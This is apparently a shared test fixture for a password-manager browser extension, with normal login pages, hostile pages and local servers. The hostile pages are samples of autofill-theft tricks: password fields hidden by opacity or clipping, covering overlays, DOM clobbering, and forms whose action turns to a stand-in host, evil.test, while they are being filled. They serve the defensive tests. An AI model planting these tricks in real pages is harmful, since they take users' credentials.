// Normal and hostile pages for the extension, with the local servers that deliver them.
// Shared by the tests for Chromium-based browsers and for Firefox.

const {execFileSync} = require("child_process");
const fs = require("fs");
const http = require("http");
const https = require("https");
const path = require("path");

const LOGIN = `<input id=u name=username><input id=p type=password name=password>`;
const form = (content, attributes = "") => `<form ${attributes}>${content}<button>Go</button></form>`;
const BOTH = {u: "ana", p: "synthetic-password"};
const NONE = {u: "", p: ""};

// name, page, expected values, expected message (the popup closes after a success)
const CASES = [
  ["ordinary login", form(LOGIN), BOTH],
  ["fields without a form", `<div>${LOGIN}</div>`, BOTH],
  ["unnamed username field", form(`<input id=u><input id=p type=password>`), BOTH],
  ["first step with only the username",
   form(`<input id=u type=email autocomplete="username webauthn">`), {u: "ana"}, undefined, 0],
  ["second step with only the password", form(`<input id=p type=password>`),
   {p: "synthetic-password"}],
  ["form created by a script",
   `<div id=x></div><script>setTimeout(()=>{x.innerHTML='${form(LOGIN)}'},100)</script>`, BOTH],
  ["fields in a shadow root",
   `<div id=x></div><script>const r=x.attachShadow({mode:"open"});r.innerHTML='${LOGIN}';
    window.extra=()=>({u:r.getElementById("u").value,p:r.getElementById("p").value})</script>`,
   BOTH],
  ["framework that tracks the value of a field",
   form(LOGIN) + `<script>const d=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,"value");
    let seen="";Object.defineProperty(p,"value",{get(){return d.get.call(p)},set(v){seen="tracked"}});
    p.addEventListener("input",()=>{seen+="input"});p.addEventListener("change",()=>{seen+="change"});
    window.extra=()=>({seen})</script>`, {...BOTH, seen: "inputchange"}],
  ["login next to a registration form",
   form(`<input id=a name=email><input id=b type=password autocomplete=new-password>
         <input id=c type=password autocomplete=new-password>`) + form(LOGIN),
   {...BOTH, a: "", b: "", c: ""}],
  ["search field before the password",
   `<input id=s name=q><form><input id=p type=password></form>`,
   {s: "", p: "synthetic-password"}],
  ["change of a password, with hints",
   form(`<input id=a type=password autocomplete=current-password>
         <input id=b type=password autocomplete=new-password><input id=c type=password>`),
   {a: "synthetic-password", b: "", c: ""}],
  ["change of a password, without hints",
   form(`<input id=a type=password><input id=b type=password><input id=c type=password>`),
   {a: "synthetic-password", b: "", c: ""}],
  ["registration, without hints",
   form(`<input id=u name=email><input id=a type=password><input id=b type=password>`),
   {u: "", a: "", b: ""}, "new password"],
  ["field for a new password",
   form(`<input id=p type=password name=newPassword>`), {p: ""}, "new password"],
  ["page without a login", `<input id=s type=search name=q>`, {s: ""}, "No login field"],
  ["frame of the same website", `<iframe id=f src="/inner" width=400 height=200></iframe>
    <script>window.extra=()=>({p:f.contentDocument.getElementById("p").value})</script>`,
   {p: "synthetic-password"}],

  // Hostile pages
  ["field hidden with display", form(`<input id=u name=username>
    <input id=p type=password style="display:none">`), {u: "ana", p: ""}, undefined, 0],
  ...[["opacity", "opacity:0.01"], ["opacity of a filter", "filter:opacity(0)"],
      ["visibility", "visibility:hidden"], ["size", "width:1px;height:1px;padding:0;border:0"],
      ["position outside the page", "position:absolute;left:-5000px"],
      ["clipping", "position:absolute;clip-path:inset(50%)"]].map(([name, style]) =>
    [`password hidden with ${name}`, form(`<input id=p type=password style="${style}">`),
     {p: ""}, "hidden or covered"]),
  ["password inside a transparent container",
   `<div style="opacity:0">${form(LOGIN)}</div>`, NONE, "hidden or covered"],
  ["password under another element",
   form(LOGIN) + `<div style="position:fixed;inset:0;background:#fff">Win a prize</div>`,
   NONE, "hidden or covered"],
  ["username hidden beside a visible password",
   form(`<input id=u name=username style="opacity:0"><input id=p type=password>`),
   {u: "", p: "synthetic-password"}],
  ["form that sends over HTTP", form(LOGIN, `action="http://login.test/"`), NONE,
   "does not use HTTPS"],
  ["sandboxed page", form(LOGIN), NONE, "changed", 0,
   {"Content-Security-Policy": "sandbox allow-scripts allow-forms"}],
  ["password field that becomes readable while it is filled",
   form(LOGIN) + `<script>u.addEventListener("input",()=>{p.type="text"})</script>`,
   {u: "ana", p: ""}, "changed", 1],
  ["form that changes its address while it is filled",
   `<form id=x>${LOGIN}</form><script>u.addEventListener("input",()=>{x.action="https://evil.test/"})
    </script>`, {u: "ana", p: ""}, "changed", 1],
  ["form whose fields imitate its methods",
   `<form action="https://evil.test/">${LOGIN}<input name=getAttribute type=hidden>
    <input name=action type=hidden value="/"></form>`, NONE, "https://evil.test"],
  ["button that sends to another website",
   `<form>${LOGIN}<button formaction="https://evil.test/x">Go</button></form>`, NONE,
   "https://evil.test"],
  ["page that replaces the functions of the browser",
   form(LOGIN) + `<script>Document.prototype.querySelectorAll=()=>[];
    Element.prototype.checkVisibility=()=>{throw 1};
    window.extra=()=>({u:u.value,p:p.value,runtime:typeof (window.chrome||{}).runtime,
                       helper:typeof window.pqcWalletPage})</script>`,
   {...BOTH, runtime: "undefined", helper: "undefined"}],
  ["login with a frame of another website",
   form(LOGIN) + `<iframe src="https://evil.test/inner" width=400 height=200></iframe>`, BOTH],
  ["only a frame of another website",
   `<iframe src="https://evil.test/inner" width=400 height=200></iframe>`, {}, "No login field"],
];

// Pages for saving a login: what they send leads to /home, or back to them with "wrong".
const sent = (content, action) => form(content, `method=post action="${action}"`);
const PAGES = {
  "/login": sent(LOGIN, "/login"),
  "/register": sent(`<input id=u name=email type=email><input id=p type=password name=password
    autocomplete=new-password><input id=c type=password name=confirm>`, "/register"),
  "/short": sent(`<input id=p type=password autocomplete=new-password maxlength=6>`, "/short"),
  "/change": sent(`<input id=o type=password name=current autocomplete=current-password>
    <input id=p type=password name=password autocomplete=new-password>
    <input id=c type=password name=confirm autocomplete=new-password>`, "/change"),
  "/step1": sent(`<input id=u name=username autocomplete=username>`, "/step1"),
  "/step2": sent(`<input id=p type=password name=password>`, "/step2"),
  "/script": `<div id=x>${LOGIN}<button type=button onclick="setTimeout(()=>{
    x.innerHTML='<p>Welcome</p>'},300)">Go</button></div>`,
  "/home": `<p id=home>Welcome</p><form><input id=n name=email><button type=button>Subscribe
    </button></form>`,
};

function startServers(directory) {
  execFileSync("openssl", ["req", "-x509", "-newkey", "ec", "-pkeyopt",
    "ec_paramgen_curve:prime256v1", "-nodes", "-days", "2", "-subj", "/CN=login.test",
    "-keyout", path.join(directory, "key"), "-out", path.join(directory, "cert")],
    {stdio: "ignore"});
  const respond = (request, response) => {
    if (request.method === "POST") {
      let data = "";
      request.on("data", (part) => { data += part; });
      request.on("end", () => {
        const next = request.url === "/step1" ? "/step2"
          : new URLSearchParams(data).get("password")?.startsWith("wrong") ? request.url : "/home";
        response.writeHead(303, {Location: next}).end();
      });
      return;
    }
    const found = request.headers.host.startsWith("login.test")
      ? CASES[Number(request.url.slice(1))] : undefined;
    const body = found ? found[1] : PAGES[request.url] ?? form(LOGIN);
    response.writeHead(200, {"Content-Type": "text/html", ...(found?.[5] ?? {})});
    response.end(`<!DOCTYPE html><title>t</title><body>${body}
      <script>window.messages=[];addEventListener("message",(e)=>messages.push(e.data))</script>`);
  };
  const options = {key: fs.readFileSync(path.join(directory, "key")),
                   cert: fs.readFileSync(path.join(directory, "cert"))};
  return Promise.all([https.createServer(options, respond), http.createServer(respond)].map(
    (server) => new Promise((resolve) => server.listen(0, "127.0.0.1", () => resolve(server)))));
}

const VALUES = `({...Object.fromEntries([...document.querySelectorAll("input[id]")].map(
  (i) => [i.id, Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value").get.call(i)])),
  ...(window.extra ? window.extra() : {})})`;
const same = (actual, expected) => Object.entries(expected).every(([k, v]) => actual[k] === v);

module.exports = {BOTH, CASES, NONE, VALUES, same, startServers};
